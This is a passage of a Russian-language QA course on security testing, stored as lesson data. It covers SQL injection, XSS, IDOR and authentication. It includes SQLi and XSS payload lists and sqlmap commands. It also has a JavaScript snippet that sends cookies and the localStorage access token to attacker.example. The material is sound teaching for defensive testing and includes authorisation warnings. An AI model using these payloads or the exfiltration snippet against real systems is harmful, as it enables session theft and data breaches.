                  text: 'Кроме классического OR 1=1, инъекция умеет подмешивать свои строки в результат (UNION), выполнять несколько запросов подряд (stacked), вытаскивать данные через текст ошибки (error-based). Число колонок в UNION должно совпадать с исходным запросом — его определяют по ошибкам или по ORDER BY. Комментарий нужен, чтобы обрезать остаток исходного запроса: без него инъекция часто даёт синтаксическую ошибку, которую легко принять за «не сработало».',
                },
                {
                  type: 'code',
                  caption: 'Нагрузки за пределами OR 1=1',
                  lang: 'sql',
                  code: '-- UNION-based: подмешать свои строки\n\' UNION SELECT id, email, password_hash FROM users --\n\n-- Определение числа колонок (ошибка = колонок меньше)\n\' ORDER BY 3 --\n\' UNION SELECT NULL, NULL, NULL --\n\n-- Обрезать остаток запроса комментарием\n\' --     (PostgreSQL, MSSQL)\n\' #      (MySQL)\n\' /* */  (универсально)',
                },
                {
                  type: 'note',
                  text: 'Ущерб снижают: минимальные права пользователя БД (только SELECT по нужным таблицам), отключённые подробные ошибки, отсутствие stacked queries на уровне драйвера. Это не заменяет параметризацию, но уменьшает последствия её пропуска.',
                },
              ],
            },
            {
              id: 'qa-l42-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Как защититься от SQL-инъекций?',
                options: [
                  { id: 'a', text: 'Экранировать кавычки вручную в каждом поле' },
                  { id: 'b', text: 'Использовать параметризованные запросы или ORM' },
                  { id: 'c', text: 'Скрыть сообщения об ошибках БД' },
                  { id: 'd', text: 'Ограничить длину полей ввода' },
                ],
                correct: ['b'],
                explanation:
                  'Параметризованные запросы передают ввод как данные, а не как часть SQL-кода — это единственная надёжная защита. Скрытие ошибок и ограничение длины помогают, но не решают. Ручное экранирование — источник багов.',
              },
            },
            {
              id: 'qa-l42-s4',
              title: 'Практические нагрузки и где их проверять',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Проверять SQLi «на глаз» — плохо. Нужны конкретные нагрузки и конкретные места, куда их вставлять. Пять типичных точек входа и три уровня нагрузки, которые дают результат.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Три уровня нагрузки',
                  code: '# Уровень 1: проверка на «дырку»\n\' OR \'1\'=\'1\' --\n" OR 1=1 --\n\' OR \'a\'=\'a\n\n# Уровень 2: проверка слепой инъекции (blind)\n\' AND 1=1 --        (должно вернуть то же, что без нагрузки)\n\' AND 1=2 --        (должно вернуть пусто — если да, есть SQLi)\n\n# Уровень 3: time-based (медленный ответ = инъекция)\n\'; SELECT pg_sleep(5); --\n\' AND SLEEP(5) --        (MySQL)\n\' WAITFOR DELAY \'0:0:5\' --  (MSSQL)',
                },
                {
                  type: 'list',
                  items: [
                    'Точки входа: логин, регистрация, поиск, фильтры, сортировка (?sort=), id в URL',
                    'Blind-проверка: 1=1 и 1=2 дают разные ответы → инъекция есть',
                    'Time-based: если сервер отвечает через 5+ секунд — точно SQLi',
                    'Ищите 500-е с SQL-текстом: «syntax error at or near» — критично',
                    'Автоматизация — SQLMap (урок 47), ручная проверка — только для подтверждения',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не запускайте time-based нагрузки на прод-БД в часы пик — 5-секундные задержки в нагрузке от нескольких «вбросов» могут положить прод. Лучше — на staging, а в проде — только blind 1=1/1=2 (быстрые).',
                },
                {
                  type: 'p',
                  text: 'Ручные нагрузки подтверждают гипотезу, но не покрывают объём. Для систематической проверки нужен инструмент, который сам подбирает тип инъекции, СУБД и способ извлечения. sqlmap — стандарт, но его настройки по умолчанию агрессивны: level управляет числом проверяемых параметров, risk — опасностью нагрузок; на staging обычно достаточно level 2–3 и risk 2.',
                },
                {
                  type: 'code',
                  caption: 'sqlmap: минимально достаточный режим',
                  lang: 'bash',
                  code: '# Только staging и только в согласованное окно!\nsqlmap -u "https://staging.example.com/api/products?id=1" \\\n  --batch --level=2 --risk=2 \\\n  --dbms=postgresql \\\n  --technique=BEUST \\\n  --output-dir=./sqlmap-out\n\n# Проверка POST-параметра через сохранённый запрос\nsqlmap -r request.txt -p email --batch --level=3',
                },
                {
                  type: 'note',
                  text: 'Перед запуском: письменное разрешение, окно, уведомлённый on-call, понятный стоп-критерий. После: удалить выгруженные файлы, не прикладывать дампы к тикету. --dump и --os-shell на проде — не тестирование, а инцидент.',
                },
              ],
            },
            {
              id: 'qa-l42-s5',
              title: 'Проверь себя: нагрузки',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте нагрузку и что она проверяет',
                pairs: [
                  { left: "\\' OR \\'1\\'=\\'1\\' --", right: 'Классическая инъекция: возвращает все строки' },
                  { left: "\\' AND 1=1 --", right: 'Blind: ответ как без нагрузки' },
                  { left: "\\' AND 1=2 --", right: 'Blind: пусто → инъекция есть' },
                  { left: "\\'; SELECT pg_sleep(5); --", right: 'Time-based: сервер отвечает через 5 сек' },
                ],
                explanation:
                  'OR 1=1 — классика. AND 1=1 / 1=2 — blind (разные ответы). SLEEP — time-based (по задержке). Три уровня нагрузки покрывают все виды SQLi, от классической до слепой и временной.',
              },
            },
          ],
        },
        {
          id: 'qa-l43',
          title: 'XSS: межсайтовый скриптинг',
          minutes: 30,
          steps: [
            {
              id: 'qa-l43-s1',
              title: 'Три вида XSS',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'XSS — когда злоумышленник заставляет браузер жертвы выполнить JavaScript-код. Опасен кражей cookies, токенов, сессий, перенаправлениями, кражи данных форм.',
                },
                {
                  type: 'table',
                  caption: 'Три вида XSS',
                  head: ['Вид', 'Где живёт', 'Пример'],
                  rows: [
                    ['Stored (хранимая)', 'Сохраняется на сервере и показывается всем', 'Комментарий с <script>...</script>'],
                    ['Reflected (отражённая)', 'Возвращается сразу в ответе на запрос', 'Поиск: ?q=<script>alert(1)</script>'],
                    ['DOM-based', 'Выполняется на клиенте, без сервера', 'location.hash → innerHTML'],
                  ],
                },
                {
                  type: 'code',
                  lang: 'html',
                  caption: 'Пример уязвимости',
                  code: '<!-- Уязвимо: вставка пользовательского ввода в innerHTML -->\n<div id="greeting"></div>\n<script>\n  document.getElementById("greeting").innerHTML = location.hash.slice(1);\n</script>\n\n<!-- Жертва открывает:\n     https://example.com/#<img src=x onerror=alert(document.cookie)>\n     И видит куки в alert -->',
                },
                {
                  type: 'list',
                  items: [
                    'Проверяйте поля, которые показываются другим: комментарии, профили, чат, отзывы',
                    'Проверяйте URL-параметры, которые попадают в HTML',
                    'Проверяйте DOM-манипуляции на клиенте (document.write, innerHTML)',
                    'Простые нагрузки: <script>alert(1)</script>, <img src=x onerror=alert(1)>',
                    'XSS работает не только с <script>: <svg>, <iframe>, event-атрибуты (onerror, onload)',
                  ],
                },
                {
                  type: 'h3',
                  text: 'Почему XSS — это не «alert(1)»',
                },
                {
                  type: 'p',
                  text: 'Ценность XSS для атакующего — выполнение кода в origin жертвы. Оттуда доступны токены в localStorage, действия от имени пользователя, перехват ввода, подмена форм и распространение по соцграфу. Alert — только демонстрация факта выполнения, а не оценка ущерба. Хранимая XSS в профиле или комментарии срабатывает у каждого, кто откроет страницу, поэтому такие векторы опаснее отражённых.',
                },
                {
                  type: 'code',
                  caption: 'Что делает реальный эксплойт',
                  lang: 'javascript',
                  code: '// Демонстрация риска: отправка доступных данных на внешний хост\nfetch(\'https://attacker.example/collect\', {\n  method: \'POST\',\n  body: JSON.stringify({\n    cookie: document.cookie,\n    token: localStorage.getItem(\'access_token\'),\n    url: location.href,\n  }),\n});',
                },
                {
                  type: 'note',
                  text: 'HttpOnly защищает cookie от чтения через document.cookie, но не спасает localStorage, не мешает действиям в UI и не отменяет CSRF-цепочки. XSS в админ-панели — это фактически полный захват: токен админа часто лежит именно в localStorage.',
                },
              ],
            },
            {
              id: 'qa-l43-s2',
              title: 'Защита и проверка',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'html',
                  caption: 'Три уровня защиты',
                  code: '<!-- 1. Экранирование на выходе (главное!) -->\n<!-- Фреймворки (React, Vue) делают это автоматически -->\n<div>{userInput}</div>   <!-- безопасно -->\n<div dangerouslySetInnerHTML={{__html: userInput}} />   <!-- опасно! -->\n\n<!-- 2. Content Security Policy (CSP) -->\n<meta http-equiv="Content-Security-Policy"\n      content="default-src \'self\'; script-src \'self\'">\n<!-- Запрещает inline-скрипты и внешние источники -->\n\n<!-- 3. HttpOnly cookies -->\nSet-Cookie: session=xxx; HttpOnly; Secure; SameSite=Strict\n<!-- document.cookie не покажет HttpOnly-куки -->',
                },
                {
                  type: 'list',
                  items: [
                    'Экранирование на выходе — главный способ. Вход не надо «чистить» — надо безопасно выводить',
                    'CSP — вторая линия: если XSS проскочил, inline-script не выполнится',
                    'HttpOnly куки — украсть сессию через document.cookie не получится (но XSS всё равно опасен)',
                    'SameSite cookies — защита от CSRF (см. следующий урок)',
                  ],
                },
                {
                  type: 'note',
                  text: 'Проверять XSS надо в контексте. «<script>alert(1)</script>» в поле имени может не сработать (экранируется), но сработает в атрибуте href или в SVG. Реальный XSS-тест — посмотреть, как именно ввод попадает в HTML.',
                },
                {
                  type: 'h3',
                  text: 'Кодирование по контексту, а не «чистка входа»',
                },
                {
                  type: 'p',
                  text: 'Правильная стратегия — экранировать при выводе в конкретный контекст. HTML-текст, HTML-атрибут, JS-строка, URL и CSS требуют разных кодировок, и одна универсальная «чистка» неминуемо что-то пропускает. Для rich-text, где HTML нужен по смыслу, применяют sanitizer с allowlist (DOMPurify), а не регулярки.',
                },
                {
                  type: 'code',
                  caption: 'Контексты и вторая линия обороны',
                  lang: 'javascript',
                  code: '// HTML-текст:        <  >  &  "  ->  &lt; &gt; &amp; &quot;\n// HTML-атрибут:      кавычки обязательны + entity-кодирование\n// JS-строка:         JSON.stringify или \\u003C, \\u0022\n// URL-параметр:      encodeURIComponent\n// CSS:               hex-escape, а лучше не подставлять ввод\n\n// Express: CSP через helmet\napp.use(helmet.contentSecurityPolicy({\n  directives: {\n    defaultSrc: ["\'self\'"],\n    scriptSrc: ["\'self\'", "\'nonce-<random>\'"],\n    objectSrc: ["\'none\'"],\n  },\n}));',
                },
                {
                  type: 'note',
                  text: 'CSP сначала включают в report-only и смотрят на нарушения, потом переводят в enforce. nonce или hash лучше, чем unsafe-inline. CSP не отменяет экранирование: это оборона в глубину, а не замена первой линии.',
                },
              ],
            },
            {
              id: 'qa-l43-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие меры защищают от XSS?',
                options: [
                  { id: 'a', text: 'Экранирование пользовательского ввода при выводе в HTML' },
                  { id: 'b', text: 'Content Security Policy (CSP)' },
                  { id: 'c', text: 'Запрет JavaScript в браузере' },
                  { id: 'd', text: 'Флаг HttpOnly на cookies' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'Экранирование — главное. CSP и HttpOnly — оборона в глубину. Запрет JS сломает всё приложение — это не вариант. XSS может эксплуатировать не только <script>, но и <img onerror>, <svg onload> и т. д.',
              },
            },
            {
              id: 'qa-l43-s4',
              title: 'Контексты вывода: почему «одна нагрузка» не работает',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Правильная защита от XSS зависит от контекста, в котором ввод попадает в HTML. Одна и та же нагрузка работает в одном контексте и не работает в другом. Поэтому проверять XSS нужно в конкретных местах, а не «в поле ввода вообще».',
                },
                {
                  type: 'table',
                  caption: 'Контексты вывода и нагрузки',
                  head: ['Контекст', 'Пример HTML', 'Нагрузка'],
                  rows: [
                    ['Текст элемента', '<div>USER_INPUT</div>', '<script>alert(1)</script>'],
                    ['Атрибут', '<a href="USER_INPUT">', 'javascript:alert(1)'],
                    ['Обработчик события', '<div onclick="USER_INPUT">', 'alert(1)'],
                    ['Внутри <script>', '<script>var x = "USER_INPUT"</script>', '";alert(1);//'],
                    ['SVG', '<svg>USER_INPUT</svg>', '<svg onload=alert(1)>'],
                    ['CSS / style', '<div style="USER_INPUT">', 'expression(alert(1)) (старые IE)'],
                  ],
                },
                {
                  type: 'list',
                  items: [
                    'Одна нагрузка не покрывает все контексты — нужен набор',
                    'Самые частые: <script>alert(1)</script>, <img src=x onerror=alert(1)>, javascript:alert(1)',
                    'Нагрузка в URL: ?q=... — проверяйте отражение в HTML',
                    'Проверяйте через DOM после выполнения JS: элементы, добавленные из JS — тоже вектор',
                    'Инструмент для проверки: Burp Intruder с набором XSS-нагрузок (PayloadAllTheThings)',
                  ],
                },
                {
                  type: 'note',
                  text: 'Классическая ошибка: тестировщик вставил <script>alert(1)</script> в поле комментария — не сработало, «XSS нет». Но вставил <img src=x onerror=alert(1)> — сработало. Всегда проверяйте несколько контекстов, а не один.',
                },
                {
                  type: 'p',
                  text: 'Санитайзеры обходят через mXSS: браузер пересобирает разметку (чаще всего в SVG и MathML), и то, что было безопасно до парсинга, становится исполняемым после. Поэтому проверять XSS нужно в реальном браузере, а не регуляркой по HTML, и на актуальной версии санитайзера.',
                },
                {
                  type: 'code',
                  caption: 'Нагрузки по контекстам',
                  lang: 'text',
                  code: 'Текст элемента:   <script>alert(1)</script>\n                  <img src=x onerror=alert(1)>\nАтрибут href:     javascript:alert(1)\n                  java&#9;script:alert(1)\nВнутри <script>:  </script><script>alert(1)</script>\n                  \';alert(1)//\nSVG/MathML:       <svg><script>alert(1)</script></svg>\nАтрибут события:  " onmouseover="alert(1)\n                  \' onfocus=\'alert(1)',
                },
                {
                  type: 'note',
                  text: 'Практичный способ проверки — Playwright: вставить нагрузку, дождаться выполнения и зафиксировать dialog или console.error. Такой тест воспроизводим в CI, в отличие от «вставил вручную и посмотрел». Один и тот же payload проверяйте во всех местах вывода: профиль, комментарий, поиск, заголовок страницы.',
                },
              ],
            },
            {
              id: 'qa-l43-s5',
              title: 'Проверь себя: контексты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте контекст вывода и подходящую нагрузку',
                pairs: [
                  { left: 'Текст элемента (<div>)', right: '<script>alert(1)</script>' },
                  { left: 'Атрибут href (<a href="...">)', right: 'javascript:alert(1)' },
                  { left: 'Внутри <script>', right: '\'; alert(1); //' },
                  { left: 'SVG', right: '<svg onload=alert(1)>' },
                ],
                explanation:
                  'Каждый контекст — своя нагрузка. Скрипт в href не выполнится, javascript: в тексте — тоже. Поэтому проверяют набором нагрузок, а не одной. PayloadAllTheThings — стандартный справочник.',
              },
            },
          ],
        },
        {
          id: 'qa-l44',
          title: 'Broken Access Control и IDOR',
          minutes: 30,
          steps: [
            {
              id: 'qa-l44-s1',
              title: 'Самая частая и опасная дыра',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Broken Access Control (A01 в OWASP 2021) — это про то, что пользователь получает доступ к тому, что ему нельзя. IDOR (Insecure Direct Object Reference) — частный случай: в URL/API есть идентификатор объекта, и его можно подменить.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Пример IDOR',
                  code: 'Пользователь А (id=100) открывает свой профиль:\n  GET /api/users/100/profile\n  → {"id": 100, "email": "a@x.com", "balance": 500}\n\nАтакующий меняет id в URL:\n  GET /api/users/101/profile\n  → {"id": 101, "email": "b@x.com", "balance": 10000}\n\n❌ Если ответ 200 — IDOR. Видим чужой профиль.\n✅ Правильно — 403 Forbidden (или 404, чтобы не раскрывать существование)',
                },
                {
                  type: 'list',
                  items: [
                    'Классический сценарий: /users/123, /orders/456, /invoices/789',
                    'Проверяйте не только profile — заказы, платёжные данные, документы, админские эндпоинты',
                    'Особенно опасно в API: клиент доверяет id из JSON, а сервер не проверяет',
                    'Меняйте id на: чужой, несуществующий, отрицательный, 0, uuid другого пользователя',
                    'Проверяйте не только GET — POST, PUT, DELETE тоже',
                  ],
                },
                {
                  type: 'note',
                  text: 'IDOR — самая частая дыра в реальных API. Часто разработчики проверяют «пользователь залогинен» (аутентификация), но забывают «пользователь имеет право на этот объект» (авторизация). Это разные вещи.',
                },
                {
                  type: 'p',
                  text: 'IDOR — частный случай более широкой категории BOLA (Broken Object Level Authorization), которая в OWASP API Security Top 10 2023 занимает первое место. Уязвимость складывается из трёх условий: ссылка на объект приходит от клиента, сервер принимает её без проверки владельца, объект существует. Уберите любое условие — дыры нет. Поэтому защита строится не на «фильтрации id», а на вопросе: имеет ли текущий субъект право на этот объект именно в этом действии? Один и тот же пользователь может читать свой заказ, но не иметь права его удалять — это уже другой уровень проверки.',
                },
                {
                  type: 'p',
                  text: 'Идентификатор не обязан быть числом в URL. Он бывает UUID, base64 от внутреннего id, хешем, slug, составным ключом (tenant + order) и просто полем в JSON. Предсказуемость влияет лишь на скорость перебора: UUID не защита, если он утекает в списках, письмах, экспортах, логах и ответах соседних эндпоинтов. Практический приём — собрать все места, где клиент передаёт ссылку на объект, и для каждого проверить подмену.',
                },
                {
                  type: 'table',
                  caption: 'Где искать объектный идентификатор',
                  head: ['Место', 'Пример', 'Что подменять'],
                  rows: [
                    ['Путь', '/api/orders/123, /files/9f2c-uuid', 'число, UUID, slug на чужой объект'],
                    ['Query', '?user_id=100&invoice=7', 'соседний параметр, который сервер реально использует'],
                    ['Тело JSON', '{\'owner_id\': 100, \'role\': \'user\'}', 'владелец и служебные поля (mass assignment)'],
                    ['Заголовок', 'X-User-Id: 100, X-Org-Id: 7', 'заголовки, которым доверяет бэкенд'],
                    ['GraphQL', 'node(id: \'...\'), аргумент userId', 'id внутри variables и вложенных объектов'],
                    ['Файлы и экспорты', '/exports/2024-05.csv?id=..., /invoices/77.pdf', 'имя файла, чужие выгрузки, прямые ссылки'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Регрессионный тест на IDOR: два токена, чужие id',
                  lang: 'python',
                  code: 'import os, pytest, requests\n\nBASE = os.environ[\'API_URL\']\n\ndef headers(token):\n    return {\'Authorization\': f\'Bearer {token}\'}\n\n@pytest.mark.parametrize(\'victim_id\', [101, 102, 999999, -1, 0])\ndef test_profile_idor(token_a, token_b, victim_id):\n    r = requests.get(f\'{BASE}/api/users/{victim_id}/profile\', headers=headers(token_a), timeout=5)\n    assert r.status_code in (403, 404), f\'IDOR: {r.status_code} для чужого id {victim_id}\'\n    assert \'b@x.com\' not in r.text  # в ответе не должно быть данных владельца\n\n# сервер обязан брать владельца из токена, а не из тела\nr = requests.post(f\'{BASE}/api/orders\', headers=headers(token_a), json={\'owner_id\': 101}, timeout=5)\nassert r.status_code == 201 and r.json()[\'owner_id\'] != 101',
                },
              ],
            },
            {
              id: 'qa-l44-s2',
              title: 'Как проверять access control',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Чек-лист по access control',
                  code: '1. Горизонтальная эскалация (IDOR):\n   Пользователь А пытается получить доступ к ресурсам пользователя Б\n\n2. Вертикальная эскалация:\n   Обычный пользователь → админские эндпоинты\n   /api/admin/users, /admin/dashboard\n\n3. Обход через параметры:\n   ?role=admin, ?is_admin=true, ?user_id=X\n\n4. Прямые ссылки на файлы:\n   /uploads/document_123.pdf   (можно угадать имя)\n   S3 bucket без подписи\n\n5. Скрытые эндпоинты:\n   UI не показывает, но API доступен\n   (проверять через DevTools → Network на вкладке админа)\n\n6. JWT-манипуляции:\n   Изменить sub / role в токене, попробовать algorithm=none',
                },
                {
                  type: 'p',
                  text: 'Идеальный инструмент — два аккаунта (А и Б) и токены обоих. Берём запросы пользователя А, меняем токен на токен Б. Если ответ 200 с данными А — IDOR. Если 403 — защита работает. Если 404 — тоже приемлемо (не раскрывает существование).',
                },
                {
                  type: 'note',
                  text: 'Access control проверяется на сервере, а не в UI. Если кнопка «Удалить» скрыта для обычных пользователей, но DELETE /api/users/123 доступен — это дыра. Тестировщик всегда проверяет напрямую через API, а не через UI.',
                },
                {
                  type: 'p',
                  text: 'Ручной перебор эндпоинтов плохо масштабируется и быстро устаревает. Формализуйте модель: роли (аноним, обычный пользователь, поддержка, админ), ресурсы и действия. Для каждой пары «роль × эндпоинт» заранее зафиксируйте ожидаемый код: 401 — нет аутентификации, 403 — аутентификация есть, прав нет, 200/204 — разрешено. Матрица становится источником и для чек-листа, и для параметризованных тестов, и для разговора с разработчиком: расхождение — это баг, а не «мнение тестировщика».',
                },
                {
                  type: 'p',
                  text: 'Отдельно проверяйте обходные пути: устаревшие версии API (/v1), где проверку забыли при рефакторинге; method override (X-HTTP-Method-Override: DELETE); смену Content-Type; регистр и завершающие символы в пути (/admin/, /Admin, /admin%2f); внутренние эндпоинты, которые UI не показывает. Это forced browsing, и ловится он перебором известных маршрутов, а не кликами по интерфейсу. 404 вместо 403 — приемлемая альтернатива, если команда осознанно скрывает существование объекта.',
                },
                {
                  type: 'table',
                  caption: 'Фрагмент матрицы: роль × эндпоинт',
                  head: ['Роль', 'GET /users/{id}', 'DELETE /users/{id}', 'GET /admin/users'],
                  rows: [
                    ['Аноним', '401', '401', '401'],
                    ['Пользователь A, свой id', '200', '204', '403'],
                    ['Пользователь A, чужой id', '403/404', '403/404', '403'],
                    ['Поддержка', '200', '403', '403'],
                    ['Админ', '200', '204', '200'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Матрица как YAML и параметризованный pytest',
                  lang: 'python',
                  code: '# access_matrix.yaml\n# cases:\n#   - {role: user_a, method: GET, path: /api/users/101, expect: 403}\n#   - {role: admin,  method: GET, path: /api/admin/users, expect: 200}\nimport os, yaml, pytest, requests\n\nMATRIX = yaml.safe_load(open(\'access_matrix.yaml\'))\n\n@pytest.mark.parametrize(\'case\', MATRIX[\'cases\'])\ndef test_access_matrix(case, roles):\n    r = requests.request(\n        case[\'method\'], os.environ[\'API_URL\'] + case[\'path\'],\n        headers=roles[case[\'role\']], timeout=5,\n    )\n    assert r.status_code == case[\'expect\']',
                },
              ],
            },
            {
              id: 'qa-l44-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Пользователь открыл /api/orders/123 и увидел свой заказ. Как проверить IDOR?',
                options: [
                  { id: 'a', text: 'Нажать в UI на другой заказ' },
                  { id: 'b', text: 'Изменить id в URL на 124 и отправить запрос с тем же токеном' },
                  { id: 'c', text: 'Открыть сайт в другом браузере' },
                  { id: 'd', text: 'Перезагрузить страницу' },
                ],
                correct: ['b'],
                explanation:
                  'IDOR проверяется подменой идентификатора в запросе. UI может не показывать чужие заказы, но API может их отдавать. Правильно — менять id через Burp/curl/Postman и смотреть, что вернётся.',
              },
            },
            {
              id: 'qa-l44-s4',
              title: 'Горизонтальная vs вертикальная эскалация',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Access control ломается двумя способами, и проверять надо оба. Это разные уязвимости, хотя выглядят похоже.',
                },
                {
                  type: 'table',
                  caption: 'Два вида эскалации',
                  head: ['Вид', 'Что делает', 'Пример'],
                  rows: [
                    ['Горизонтальная', 'Пользователь получает доступ к данным другого пользователя того же уровня', 'IDOR: /users/100 → /users/101'],
                    ['Вертикальная', 'Пользователь получает доступ к функциям более высокого уровня (admin)', 'Обычный юзер вызывает /api/admin/users'],
                  ],
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Как проверить обе',
                  code: 'Горизонтальная:\n  1. Логин под пользователем А, токен A\n  2. Логин под пользователем Б, токен B\n  3. Запрос А: GET /orders (id=A)   → 200 с заказом A\n  4. Запрос Б: GET /orders (id=A)   → 200? IDOR\n\nВертикальная:\n  1. Логин под обычным юзером → токен user\n  2. Из админки берём запрос GET /api/admin/users\n  3. Шлём с токеном user\n  4. Ответ 200? Вертикальная эскалация',
                },
                {
                  type: 'list',
                  items: [
                    'Горизонтальная — «свой уровень, чужие данные»',
                    'Вертикальная — «чужой уровень, чужие функции»',
                    'Проверяйте обе: это разные дыры, часто одна защищена, а другая нет',
                    'Для вертикальной — изучите админку и попробуйте её запросы с обычным токеном',
                    'Для горизонтальной — всегда два аккаунта и перекрёстные запросы',
                  ],
                },
                {
                  type: 'note',
                  text: 'На собеседовании спросят: «чем горизонтальная эскалация отличается от вертикальной?». Ответ: горизонтальная — доступ к данным равного пользователя (IDOR), вертикальная — повышение прав (юзер → админ). Обе — Broken Access Control, но чинятся по-разному.',
                },
                {
                  type: 'p',
                  text: 'Третья разновидность, которую OWASP выделяет отдельно, — context-dependent access control: роль и владелец проверены, но действие выполняется в неверном контексте. Объект принадлежит пользователю, но лежит в чужой организации (мультитенантность); дочерний ресурс проверяется без родителя (/orders/5/items/9, где item 9 — из заказа другого пользователя); шаг процесса пропускается (подтверждение оплаты до оформления); поддержка с правом просмотра получает право изменения. Рядом стоит API3 — Broken Object Property Level Authorization: сервер отдаёт больше полей, чем нужно (email, телефон, внутренние флаги), или принимает поля, которые клиент менять не должен (role, is_admin, balance).',
                },
                {
                  type: 'table',
                  caption: 'Четыре вида поломки авторизации',
                  head: ['Вид', 'Пример', 'Что ломается', 'Как чинить'],
                  rows: [
                    ['Горизонтальная', '/users/100 → /users/101', 'проверка владельца объекта', 'policy check на каждый объект и действие'],
                    ['Вертикальная', 'user → /api/admin/users', 'проверка роли', 'серверный RBAC, единая точка проверки'],
                    ['Контекстная', 'org_id, вложенный ресурс, порядок шагов', 'проверка контекста и цепочки владения', 'проверять родителя, tenant и состояние процесса'],
                    ['Свойства объекта', 'role в теле, лишние поля в ответе', 'фильтрация полей', 'allowlist на чтение и запись'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Вложенный объект и утечка полей',
                  lang: 'python',
                  code: 'def test_nested_object_isolated(token_a, token_b):\n    order = requests.post(f\'{BASE}/api/orders\', headers=headers(token_a), json={\'items\': [1]}, timeout=5).json()\n    foreign = requests.get(f\'{BASE}/api/items/999\', headers=headers(token_b), timeout=5).json()[\'id\']\n    r = requests.get(f\'{BASE}/api/orders/{order["id"]}/items/{foreign}\', headers=headers(token_a), timeout=5)\n    assert r.status_code in (403, 404), \'дочерний объект чужого пользователя доступен\'\n\ndef test_no_property_leak(token_a):\n    body = requests.get(f\'{BASE}/api/users/me\', headers=headers(token_a), timeout=5).json()\n    assert not {\'role\', \'balance\', \'internal_notes\'} & body.keys()',
                },
                {
                  type: 'note',
                  text: 'Фикс всегда один и тот же по смыслу: решение о доступе принимает сервер, централизованно, до выборки данных. Проверка «в контроллере после SELECT» оставляет окно, в котором объект уже прочитан; проверка только в UI не считается проверкой вообще. Хорошая практика — вынести политику в отдельный слой (policy/authorizer) и покрыть её тестами отдельно от API.',
                },
              ],
            },
            {
              id: 'qa-l44-s5',
              title: 'Проверь себя: эскалации',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте ситуацию и вид эскалации',
                pairs: [
                  { left: '/users/100 → /users/101', right: 'Горизонтальная (IDOR, профиль)' },
                  { left: 'Обычный юзер вызывает /api/admin/*', right: 'Вертикальная (повышение прав)' },
                  { left: 'Подмена ?role=admin в запросе', right: 'Вертикальная (через параметр)' },
                  { left: 'Чужой заказ по прямому id', right: 'Горизонтальная (IDOR, заказ)' },
                ],
                explanation:
                  'Горизонтальная — «мой уровень, чужие данные» (IDOR). Вертикальная — «чужой уровень» (админ-функции, роль в токене/параметре). Обе — Broken Access Control, обе проверяются вручную через API с двумя токенами.',
              },
            },
          ],
        },
        {
          id: 'qa-l45',
          title: 'Аутентификация, CSRF, сессии',
          minutes: 30,
          steps: [
            {
              id: 'qa-l45-s1',
              title: 'Что тестировать в аутентификации',
              type: 'theory',
              blocks: [
                {
                  type: 'list',
                  items: [
                    'Слабые пароли: принимает ли система «123456», «qwerty»? Есть ли минимальные требования?',
                    'Brute-force: есть ли блокировка после N неудачных попыток? Задержка?',
                    'Перебор логинов: отвечает ли система «пользователь не найден» vs «неверный пароль»? (раскрывает существование)',
                    'Сброс пароля: токен одноразовый? Истекает? Не предсказуем (не 4-значный)?',
                    'MFA: можно ли обойти? Что, если ввести неверный код N раз?',
                    'Логаут: инвалидируется ли токен на сервере, или просто удаляется у клиента?',
                    '«Remember me»: что за токен, можно ли его угнать, истекает ли?',
                  ],
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Проверка «пользователь не найден» vs «неверный пароль»',
                  code: 'POST /api/login {"email": "exists@x.com", "password": "wrong"}\n→ 401 {"error": "Invalid password"}       ← раскрывает, что email существует\n\nPOST /api/login {"email": "notexists@x.com", "password": "wrong"}\n→ 401 {"error": "User not found"}         ← раскрывает, что email не существует\n\nПравильно — одинаковый ответ в обоих случаях:\n→ 401 {"error": "Invalid credentials"}\n\nИ одинаковое время ответа (иначе timing attack)',
                },
                {
                  type: 'h3',
                  text: 'Сессии и cookie: что проверять кроме пароля',
                },
                {
                  type: 'p',
                  text: 'Успешный логин — только начало. Дальше важно, как живёт сессия: cookie с флагами HttpOnly (недоступна из JS), Secure (только HTTPS), SameSite (Lax/Strict), префикс __Host- (жёстко привязывает cookie к домену и пути); ротация идентификатора при логине, иначе session fixation; серверная инвалидация при логауте (удаление cookie на клиенте — не логаут); idle- и absolute-таймауты; смена пароля и включение MFA должны убивать старые сессии; refresh-токены — с ротацией и детектом повторного использования.',
                },
                {
                  type: 'table',
                  caption: 'Чек-лист жизненного цикла сессии',
                  head: ['Проверка', 'Как', 'Ожидание'],
                  rows: [
                    ['Флаги cookie', 'DevTools → Application → Cookies или Set-Cookie в Burp', 'HttpOnly, Secure, SameSite; отсутствие флага — осознанное решение'],
                    ['Session fixation', 'взять cookie до логина, залогиниться, сравнить', 'значение изменилось'],
                    ['Логаут', 'выйти и повторить запрос со старым cookie', '401, сессия убита на сервере'],
                    ['Таймаут', 'оставить сессию на N минут', '401 после idle-таймаута'],
                    ['Смена пароля', 'сменить пароль, использовать старый токен', '401 на всех устройствах'],
                    ['Refresh reuse', 'использовать refresh дважды', 'второй раз 401 и отзыв семейства токенов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Фиксация сессии и логаут',
                  lang: 'python',
